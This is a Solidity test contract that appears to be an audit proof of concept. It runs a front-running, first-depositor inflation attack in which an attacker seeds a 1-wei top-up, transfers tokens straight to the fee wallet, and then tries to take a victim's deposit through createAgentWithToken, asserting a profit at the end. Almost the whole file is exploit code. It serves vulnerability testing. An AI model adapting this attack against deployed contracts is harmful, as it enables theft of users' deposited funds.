// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9103_L11_r3 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant VICTIM = address(0xCAFE);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Cache fee wallet BEFORE any prank so the view call does not consume the prank.
        address feeWallet = blueprint.feeCollectionWalletAddress();

        vm.startPrank(ATTACKER);
        mockToken.mint(ATTACKER, 1000e18);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);

        // Step 1: attacker front-runs with a 1 wei seed top-up (first depositor)
        vm.prank(ATTACKER);
        blueprint.userTopUp(address(mockToken), 1);

        // Step 2: attacker inflates the fee wallet pool with a direct transfer
        vm.prank(ATTACKER);
        mockToken.transfer(feeWallet, 100e18);

        // Step 3: victim's top-up lands
        vm.prank(VICTIM);
        blueprint.userTopUp(address(mockToken), 1000e18);

        // Step 4: attacker tries to extract the victim's top-up via createAgentWithToken
        bytes32 pid = keccak256("attacker-project");
        vm.prank(ATTACKER);
        blueprint.createAgentWithToken(pid, "proposal", address(0), "url", address(mockToken));

        uint256 attackerAfter = mockToken.balanceOf(ATTACKER);

        // Harmful outcome: attacker should have profited from victim's top-up
        assertGt(attackerAfter, attackerBefore, "attacker did not profit");
    }
}
